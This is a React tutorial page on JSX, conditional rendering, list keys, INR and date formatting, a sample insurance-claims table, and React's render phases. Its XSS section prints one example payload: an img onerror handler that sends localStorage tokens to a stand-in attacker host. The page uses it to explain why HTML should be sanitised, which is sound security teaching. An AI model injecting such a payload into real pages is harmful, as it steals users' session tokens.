# JSX & Rendering

How JSX turns into JavaScript, the JSX syntax rules, embedding expressions, conditional rendering, rendering lists with keys, displaying the sample claims as a table with INR and date formatting, and how React's render and commit phases work.

## 1. What JSX Compiles To

JSX is syntax sugar. The build tool (Vite with `@vitejs/plugin-react`) converts it into function calls that create **React elements**: plain objects describing what to show.

```tsx
// You write
const badge = <span className="badge">Pending</span>;

// Compiled (automatic JSX runtime, React 17+)
import { jsx as _jsx } from 'react/jsx-runtime';
const badge = _jsx('span', { className: 'badge', children: 'Pending' });

// Classic runtime (old), why files used to need "import React"
const badge = React.createElement('span', { className: 'badge' }, 'Pending');
```

The result is just an object:

```text
{ type: 'span', props: { className: 'badge', children: 'Pending' }, key: null, ... }
```

**Consequences**

- JSX is an **expression**: store it in variables, return it, pass it as props, put it in arrays.
- Lowercase tags (`<div>`) become strings (DOM elements); capitalised tags (`<ClaimRow>`) refer to a variable (your component). So components **must start with a capital letter**.
- With the automatic runtime (`"jsx": "react-jsx"` in tsconfig) you do **not** need `import React from 'react'` in every file.
- JSX is not HTML and not a template language like Razor; it is JavaScript.

**Razor vs JSX**

| Razor (`.cshtml`) | JSX (`.tsx`) |
| --- | --- |
| `@Model.PatientName` | `{claim.patientName}` |
| `@if (x) { <p>..</p> }` | `{x && <p>..</p>}` |
| `@foreach (var c in Model) { ... }` | `{claims.map(c => <Row key={c.claimId} ... />)}` |
| `class="..."` | `className="..."` |
| Runs on the server, outputs HTML | Runs in the browser, outputs element objects |

## 2. JSX Rules

**1. Return a single root.** Use a **fragment** (`<>...</>`) when you do not want an extra `<div>`.

```tsx
// Error: adjacent JSX elements must be wrapped
// return <h1>Claims</h1><ClaimsTable />;

return (
  <>
    <h1>Claims</h1>
    <ClaimsTable claims={claims} />
  </>
);

// Fragment with a key (in lists) needs the long form
import { Fragment } from 'react';
<Fragment key={c.claimId}><dt>{c.claimId}</dt><dd>{c.status}</dd></Fragment>
```

**2. Close every tag.** `<input />`, `<br />`, `<img />`, `<ClaimsTable />`.

**3. Attribute names are camelCase DOM properties.**

| HTML | JSX | Why |
| --- | --- | --- |
| `class` | `className` | `class` is a JS keyword |
| `for` | `htmlFor` | `for` is a JS keyword |
| `onclick` | `onClick` | camelCase events, pass a function |
| `tabindex` | `tabIndex` | camelCase |
| `readonly` | `readOnly` | camelCase |
| `maxlength` | `maxLength` | camelCase |
| `style="color: red"` | `style={{ color: 'red' }}` | Object, camelCase properties |
| `<!-- comment -->` | `{/* comment */}` | JS comment in braces |
| `aria-label`, `data-id` | `aria-label`, `data-id` | Kept as is (hyphenated) |

```tsx
<label htmlFor="status">Status</label>
<select id="status" className="form-select" onChange={handleChange} tabIndex={0}>
  <option value="All">All</option>
</select>

<div style={{ backgroundColor: '#fef3c7', padding: 8, fontWeight: 600 }}>
  {/* numbers get 'px' automatically for size properties */}
  Pending review
</div>
<tr data-claim-id={claim.claimId} aria-selected={isSelected}>...</tr>
```

**4. Boolean attributes:** `<button disabled>` equals `disabled={true}`; `disabled={false}` omits it.

**5. Parentheses** around multi-line JSX avoid the automatic-semicolon-insertion trap after `return`.

## 3. Embedding Expressions

Anything inside `{ }` is a JavaScript **expression** (something that produces a value). Statements (`if`, `for`, `switch`) are not allowed directly.

```tsx
const claim = sampleClaims[1];   // 1002

<p>Patient: {claim.patientName}</p>
<p>Amount: {formatInr(claim.amount)}</p>
<p>Ratio: {((claim.approvedAmount ?? 0) / claim.amount * 100).toFixed(1)}%</p>
<p className={claim.status === 'Pending' ? 'text-amber' : 'text-muted'}>{claim.status}</p>
<img src={`/icons/${claim.status.toLowerCase()}.svg`} alt={claim.status} />
<button onClick={() => alert(claim.claimId)}>Show id</button>
```

**What renders**

| Value | Output |
| --- | --- |
| string, number | Text (numbers include `0` and `NaN`) |
| JSX element | The element |
| array of elements | Each item (needs keys) |
| `null`, `undefined`, `true`, `false` | Nothing |
| plain object `{...}` | **Error**: "Objects are not valid as a React child" |
| `Date` object | **Error**: format it to a string first |

**Escaping:** text in `{}` is escaped automatically. `{'<script>alert(1)</script>'}` shows the literal text; it does not run. This is React's built-in XSS protection.

## 4. Conditional Rendering

```tsx
function ClaimActions({ claim, canApprove }: { claim: Claim; canApprove: boolean }) {
  // 1. Early return: nothing to show
  if (claim.status !== 'Pending') return null;

  return (
    <div>
      {/* 2. && : render or nothing */}
      {canApprove && <button>Approve</button>}

      {/* 3. Ternary: one or the other */}
      {claim.amount > 100000 ? <span className="warn">Needs senior review</span> : <span>Standard</span>}
    </div>
  );
}

// 4. Variable assigned with if/else (complex logic outside JSX)
let content: React.ReactNode;
if (loading) content = <Spinner />;
else if (error) content = <p role="alert">{error}</p>;
else if (claims.length === 0) content = <p>No claims found.</p>;
else content = <ClaimsTable claims={claims} />;
return <section>{content}</section>;

// 5. Lookup object instead of a long ternary chain
const statusHint: Record<ClaimStatus, string> = {
  Pending: 'Awaiting review', Approved: 'Payment due', Rejected: 'Closed', Settled: 'Paid',
};
<span>{statusHint[claim.status]}</span>
```

**The `0 &&` pitfall**

```tsx
{claims.length && <ClaimsTable claims={claims} />}   // renders "0" when empty
{claims.length > 0 && <ClaimsTable claims={claims} />}   // correct

{claim.approvedAmount && <p>Approved: {formatInr(claim.approvedAmount)}</p>}
// Claim 1004 has approvedAmount 0: renders "0" instead of the line
{claim.approvedAmount != null && <p>Approved: {formatInr(claim.approvedAmount)}</p>}
```

Rule: the left side of `&&` in JSX should always be a **real boolean**.

**Hiding vs not rendering:** `{show && <Panel/>}` unmounts the panel (its state is lost). `<Panel hidden={!show}/>` or a CSS class keeps it mounted.

## 5. Rendering Lists and Keys

Use `map` to turn an array of data into an array of elements. Each item needs a **`key`** prop that is unique among its siblings and **stable** across renders.

```tsx
<ul>
  {claims.map(claim => (
    <li key={claim.claimId}>
      {claim.claimId} - {claim.patientName} - {claim.status}
    </li>
  ))}
</ul>
```

```text
1001 - Ravi Kumar - Settled
1002 - Ravi Kumar - Pending
1003 - Sunita Shah - Approved
...
```

**Why keys matter:** after a re-render React matches old and new children **by key**. With a stable key, React knows "row 1002 moved", "row 1004 was removed". Without good keys it matches by position and may reuse the wrong DOM node and the wrong component state.

**Why index keys are bad (when the list can change)**

```tsx
// BAD when sorting, filtering, inserting or deleting
{claims.map((claim, index) => <ClaimRow key={index} claim={claim} />)}
```

Imagine each row has a "notes" `<input>` with local state. You type "check bill" into row 0 (claim 1001), then sort by amount descending. Claim 1005 is now at index 0, so React reuses the component with **key 0** and its state: the note "check bill" now appears next to claim 1005.

| Key choice | OK? |
| --- | --- |
| Database id (`claim.claimId`) | Best |
| Natural unique value (`policyNo` if unique per list) | Good |
| Array index | Only for static lists that never reorder, filter or change |
| `Math.random()` / `crypto.randomUUID()` in render | Never: new key every render, remounts everything |

**Key rules**

- Keys go on the **outermost element returned from `map`**, not inside the child component.
- Keys only need to be unique among siblings, not globally.
- `key` is not passed to the component as a prop; pass `id` separately if the child needs it.
- Changing a component's key **resets** it (a deliberate trick: `<ClaimForm key={claimId} />` gives a fresh form per claim).

**Filter and sort before mapping**

```tsx
const visible = claims
  .filter(c => statusFilter === 'All' || c.status === statusFilter)
  .toSorted((a, b) => b.claimDate.localeCompare(a.claimDate));   // ISO dates sort as strings

return <ul>{visible.map(c => <li key={c.claimId}>{c.patientName}</li>)}</ul>;
```

## 6. Formatting Dates and INR Amounts

Use the built-in `Intl` APIs; create formatters once (module level), not on every render.

```ts
// src/lib/format.ts
const inr = new Intl.NumberFormat('en-IN', { style: 'currency', currency: 'INR' });
const inrNoDecimals = new Intl.NumberFormat('en-IN', {
  style: 'currency', currency: 'INR', maximumFractionDigits: 0,
});
const shortDate = new Intl.DateTimeFormat('en-IN', { day: '2-digit', month: 'short', year: 'numeric' });

export const formatInr = (amount: number) => inr.format(amount);
export const formatInrWhole = (amount: number) => inrNoDecimals.format(amount);
export const formatDate = (iso: string) => shortDate.format(new Date(iso));
export const formatAmountOrDash = (amount: number | null) => (amount == null ? '-' : formatInr(amount));
```

```text
formatInr(45000)          ₹45,000.00
formatInr(120000)         ₹1,20,000.00     (Indian lakh grouping)
formatInr(250000)         ₹2,50,000.00
formatInrWhole(230000)    ₹2,30,000
formatDate('2025-09-02')  02 Sept 2025     (exact month text varies by browser/ICU version)
formatAmountOrDash(null)  -
```

**Date gotcha:** `new Date('2025-09-02')` parses a date-only string as **UTC midnight**. In time zones west of UTC it can display as the previous day. India (UTC+5:30) is safe, but for robustness either format with `timeZone: 'UTC'` or parse the parts yourself. The API sends `DateOnly` as `"2025-09-02"`.

**C# comparison:** `amount.ToString("C", new CultureInfo("en-IN"))` and `date.ToString("dd MMM yyyy")`.

## 7. Rendering the Sample Claims as a Table

```ts
// src/features/claims/sampleClaims.ts (hard-coded until Fetching Data from APIs)
import type { Claim } from './types';

export const sampleClaims: Claim[] = [
  { claimId: 1001, policyNo: 'POL-1001', patientName: 'Ravi Kumar', hospitalName: 'City Care', claimDate: '2025-05-10', amount: 45000, approvedAmount: 40000, status: 'Settled' },
  { claimId: 1002, policyNo: 'POL-1001', patientName: 'Ravi Kumar', hospitalName: 'Lifeline', claimDate: '2025-09-02', amount: 120000, approvedAmount: null, status: 'Pending' },
  { claimId: 1003, policyNo: 'POL-1002', patientName: 'Sunita Shah', hospitalName: 'Lifeline', claimDate: '2025-07-15', amount: 30000, approvedAmount: 30000, status: 'Approved' },
  { claimId: 1004, policyNo: 'POL-1002', patientName: 'Sunita Shah', hospitalName: 'City Care', claimDate: '2025-12-01', amount: 85000, approvedAmount: 0, status: 'Rejected' },
  { claimId: 1005, policyNo: 'POL-1003', patientName: 'Arjun Mehta', hospitalName: 'Apollo Plus', claimDate: '2024-03-20', amount: 250000, approvedAmount: 230000, status: 'Settled' },
  { claimId: 1006, policyNo: 'POL-1003', patientName: 'Arjun Mehta', hospitalName: 'Apollo Plus', claimDate: '2024-08-11', amount: 60000, approvedAmount: 60000, status: 'Settled' },
  { claimId: 1007, policyNo: 'POL-1004', patientName: 'Kavya Nair', hospitalName: 'City Care', claimDate: '2025-11-05', amount: 15000, approvedAmount: null, status: 'Pending' },
];
```

```tsx
// src/features/claims/ClaimsList.tsx
import { sampleClaims } from './sampleClaims';
import { formatInr, formatDate, formatAmountOrDash } from '@/lib/format';

export default function ClaimsList() {
  const claims = sampleClaims;
  const total = claims.reduce((sum, c) => sum + c.amount, 0);
  const pendingCount = claims.filter(c => c.status === 'Pending').length;

  if (claims.length === 0) return <p>No claims found.</p>;

  return (
    <section>
      <h1>Claims</h1>
      <p>
        {claims.length} claims, {pendingCount} pending, total claimed {formatInr(total)}
      </p>

      <table className="claims-table">
        <thead>
          <tr>
            <th>Claim</th>
            <th>Policy</th>
            <th>Patient</th>
            <th>Hospital</th>
            <th>Date</th>
            <th className="num">Amount</th>
            <th className="num">Approved</th>
            <th>Status</th>
          </tr>
        </thead>
        <tbody>
          {claims.map(claim => (
            <tr key={claim.claimId} className={claim.status === 'Pending' ? 'row-pending' : undefined}>
              <td>{claim.claimId}</td>
              <td>{claim.policyNo}</td>
              <td>{claim.patientName}</td>
              <td>{claim.hospitalName}</td>
              <td>{formatDate(claim.claimDate)}</td>
              <td className="num">{formatInr(claim.amount)}</td>
              <td className="num">{formatAmountOrDash(claim.approvedAmount)}</td>
              <td>
                <span className={`badge badge-${claim.status.toLowerCase()}`}>{claim.status}</span>
              </td>
            </tr>
          ))}
        </tbody>
      </table>
    </section>
  );
}
```

```text
7 claims, 2 pending, total claimed ₹6,05,000.00

Claim  Policy    Patient      Hospital     Date         Amount         Approved       Status
1001   POL-1001  Ravi Kumar   City Care    10 May 2025  ₹45,000.00     ₹40,000.00     Settled
1002   POL-1001  Ravi Kumar   Lifeline     02 Sept 2025 ₹1,20,000.00   -              Pending
1003   POL-1002  Sunita Shah  Lifeline     15 Jul 2025  ₹30,000.00     ₹30,000.00     Approved
1004   POL-1002  Sunita Shah  City Care    01 Dec 2025  ₹85,000.00     ₹0.00          Rejected
1005   POL-1003  Arjun Mehta  Apollo Plus  20 Mar 2024  ₹2,50,000.00   ₹2,30,000.00   Settled
1006   POL-1003  Arjun Mehta  Apollo Plus  11 Aug 2024  ₹60,000.00     ₹60,000.00     Settled
1007   POL-1004  Kavya Nair   City Care    05 Nov 2025  ₹15,000.00     -              Pending
```

Note claim 1004 shows `₹0.00` (not `-`) because the null check uses `== null`, not a falsy check. The next page (Components & Props) splits this into `ClaimsTable`, `ClaimRow` and `StatusBadge`.

## 8. How React Renders and Re-renders

Rendering has two phases.

```mermaid
flowchart LR
    T[Trigger<br/>initial mount or setState] --> R[Render phase<br/>call component functions<br/>build new element tree<br/>diff with previous]
    R --> C[Commit phase<br/>apply DOM changes<br/>update refs<br/>run layout effects]
    C --> P[Browser paints]
    P --> E[useEffect callbacks run]
```

| Phase | What happens | Rules |
| --- | --- | --- |
| **Trigger** | Initial `root.render()`, or a state update (`setX`), or a parent re-render, or a context change | |
| **Render** | React calls your component function to get JSX; reconciles with the last tree | Must be **pure**: no side effects, no DOM access, no fetch, no mutation of external values. May be called more than once or discarded |
| **Commit** | React applies the minimal DOM changes; attaches refs; runs `useLayoutEffect` | Side effects are allowed here (via effects) |
| **Effects** | `useEffect` callbacks run after paint | Fetching, subscriptions, timers |

**What causes a component to re-render**

1. Its own state changes (`useState` / `useReducer` setter with a **different** value; `Object.is` comparison).
2. Its parent re-renders (by default, all children re-render too, even if props are identical).
3. A context it reads changes.

Props changing is not a separate trigger: props only change because the parent re-rendered.

**Re-render does not mean DOM update.** React re-runs the function, but if the output is the same, no DOM changes are committed. Re-renders are usually cheap; optimise only when measured (`memo`, `useMemo`, or the React Compiler; see the Performance Optimization page).

**Render must be pure**

```tsx
let renderCount = 0;
function ClaimsHeader({ claims }: { claims: Claim[] }) {
  renderCount++;                       // BAD: mutating outside value during render
  claims.sort((a, b) => a.amount - b.amount);   // BAD: mutates the prop (and parent's state)
  document.title = 'Claims';           // BAD: DOM side effect in render (use an effect or <title>)
  const sorted = claims.toSorted((a, b) => a.amount - b.amount);   // GOOD: derive new value
  return <h2>{sorted.length} claims</h2>;
}
```

## 9. StrictMode and the Double Render

`<StrictMode>` (in `main.tsx`) enables development-only checks:

- Calls component functions, initialisers and reducers **twice** to expose impure render logic.
- Runs effects **mount, cleanup, mount** to expose missing cleanup (e.g. a subscription that is never removed, a fetch without abort).
- Warns about deprecated APIs.
- In React 19, reuses memoised results from the first render on the second call, and the second console.log is dimmed in DevTools.

```tsx
function ClaimsList() {
  console.log('render');   // logs twice in development, once in production
  useEffect(() => {
    console.log('effect');                  // effect, cleanup, effect in dev
    return () => console.log('cleanup');
  }, []);
}
```

**Do not remove StrictMode to "fix" double API calls.** Fix the effect instead (abort the request in cleanup), or use a data library (RTK Query, TanStack Query) that deduplicates. Production behaviour is unaffected.

## 10. dangerouslySetInnerHTML and XSS

React escapes all text. To inject raw HTML you must use the deliberately ugly prop `dangerouslySetInnerHTML`.

```tsx
// Renders HTML from a string: DANGEROUS if the string contains user input
<div dangerouslySetInnerHTML={{ __html: claim.notesHtml }} />
```

If `notesHtml` contains `<img src=x onerror="fetch('https://evil.example/steal?t='+localStorage.token)">`, that script runs in your users' browsers: **cross-site scripting (XSS)**. An attacker who can save a claim note could steal access tokens of every claims officer who views it.

**Rules**

- Prefer plain text: `{claim.notes}` is always safe.
- If you must render HTML (rich text from an editor, CMS content), **sanitise** it first with a library like **DOMPurify**:

```tsx
import DOMPurify from 'dompurify';

function ClaimNotes({ html }: { html: string }) {
  const clean = DOMPurify.sanitize(html);          // strips scripts, event handlers, javascript: URLs
  return <div className="notes" dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

- Also sanitise on the server when saving (defence in depth).
- Other XSS holes React does not cover: `href={userUrl}` with a `javascript:` URL (React 19 blocks `javascript:` URLs in `href`/`src` attributes; still validate URLs), and `eval`/`new Function` on user data.

**.NET comparison:** like `@Html.Raw(...)` in Razor: Razor encodes by default, `Html.Raw` opts out.

## 11. Important Points, Cheat Sheet, Checklist and Interview Questions

**Important points**

- JSX compiles to `jsx()` / `createElement` calls that return plain element objects.
- Components start with a capital letter; lowercase tags are DOM elements.
- One root per return (use fragments); close every tag; `className`, `htmlFor`, camelCase attributes, `style` is an object.
- `{}` holds expressions, not statements. Objects and Dates cannot be rendered directly.
- Conditional rendering: early return, `&&`, ternary, variables, lookup objects. Keep the left side of `&&` boolean.
- Lists: `map` with a stable unique `key` (e.g. `claimId`); avoid index keys for dynamic lists, never random keys.
- Format money with `Intl.NumberFormat('en-IN', { style: 'currency', currency: 'INR' })`; create formatters once.
- Render phase must be pure; commit applies DOM changes; effects run after paint.
- A component re-renders when its state changes, its parent re-renders, or a context it uses changes.
- StrictMode double-invokes render and effects in development only.
- React escapes text; `dangerouslySetInnerHTML` bypasses it and needs sanitising (DOMPurify).

**Cheat sheet**

```tsx
return (
  <>
    <label htmlFor="q">Search</label>
    <input id="q" className="input" value={q} onChange={e => setQ(e.target.value)} />
    <div style={{ marginTop: 8 }}>{/* comment */}</div>

    {loading ? <Spinner /> : null}
    {claims.length > 0 && <p>{claims.length} claims</p>}
    {claim.approvedAmount != null && <p>{formatInr(claim.approvedAmount)}</p>}

    <ul>
      {claims.map(c => (
        <li key={c.claimId}>{c.patientName}: {formatInr(c.amount)}</li>
      ))}
    </ul>
  </>
);

const inr = new Intl.NumberFormat('en-IN', { style: 'currency', currency: 'INR' });
inr.format(120000);            // ₹1,20,000.00
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }} />
```

**Checklist**

- [ ] Show what a JSX element compiles to
- [ ] List the JSX attribute differences from HTML
- [ ] Use all four conditional rendering styles
- [ ] Fix the `0 &&` bug and the `approvedAmount` 0 bug
- [ ] Render the sample claims table with `claimId` keys
- [ ] Explain the index-key bug with a sorting example
- [ ] Format INR amounts and dates with `Intl`
- [ ] Explain render vs commit and what triggers a re-render
- [ ] Explain why StrictMode logs twice
- [ ] Explain the XSS risk of `dangerouslySetInnerHTML`

**Interview questions (short answers)**

1. **What is JSX?** A syntax extension that lets you write HTML-like markup in JavaScript; it compiles to function calls returning React elements.
2. **Is JSX required?** No, you could call `createElement` directly, but JSX is universal in practice.
3. **Why `className` instead of `class`?** JSX is JavaScript and `class` is a reserved word; JSX uses DOM property names.
4. **What is a fragment?** `<>...</>` groups children without adding a DOM node.
5. **Why do lists need keys?** So React can match items between renders and preserve the right DOM and state for each.
6. **Why avoid index as key?** When items are reordered, inserted or removed, indexes shift, so state and DOM get attached to the wrong items.
7. **Why does `{count && <X/>}` render 0?** `&&` returns the left operand when falsy, and React renders the number 0.
8. **What are the render and commit phases?** Render calls components to compute the new tree (pure, can be repeated); commit applies DOM changes and runs layout effects.
9. **When does a component re-render?** When its state changes, its parent re-renders, or a consumed context changes.
10. **Does a re-render always update the DOM?** No; React commits only differences.
11. **Why does my component render twice in development?** StrictMode double-invokes rendering (and effects) to catch impure code; production renders once.
12. **What is `dangerouslySetInnerHTML`?** A prop that injects raw HTML, bypassing escaping; sanitise input to prevent XSS.
13. **How does React protect against XSS by default?** It escapes all values rendered in `{}` as text.
14. **Can you render an object in JSX?** No; render its properties or `JSON.stringify` it.
15. **What does changing a component's `key` do?** React treats it as a new component instance and remounts it, resetting state.
